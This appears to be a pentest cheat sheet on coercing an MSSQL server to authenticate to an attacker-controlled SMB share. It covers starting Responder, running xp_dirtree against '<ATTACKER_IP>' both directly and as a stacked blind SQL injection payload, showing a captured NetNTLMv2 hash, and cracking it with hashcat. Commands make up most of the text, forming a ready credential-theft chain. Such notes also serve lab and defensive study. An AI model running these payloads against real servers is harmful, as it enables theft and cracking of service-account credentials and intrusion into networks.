# Leaking NetNTLM Hashes

## 1. Concept

MSSQL service accounts often have network access. Coerce the server to authenticate to an SMB share you control and capture its NetNTLMv2 hash.

---

## 2. Start Responder

```bash
sudo responder -I tun0
```

Make sure the SMB server shows [ON], otherwise set SMB = On in Responder.conf.

---

## 3. Trigger the Auth

xp_dirtree lists a share, which forces authentication.

```sql
EXEC master..xp_dirtree '\\<ATTACKER_IP>\myshare', 1, 1;
```

As a blind injection payload:

```sql
';EXEC master..xp_dirtree '\\<ATTACKER_IP>\myshare', 1, 1;--
```

Responder then captures the hash.

```
[SMB] NTLMv2-SSP Username : SQL01\jason
[SMB] NTLMv2-SSP Hash     : jason::SQL01:bd7f162c24a39a0f:94DF80C5ABBA...
```

---

## 4. Crack It

```bash
hashcat -m 5600 <hash> <wordlist>
```
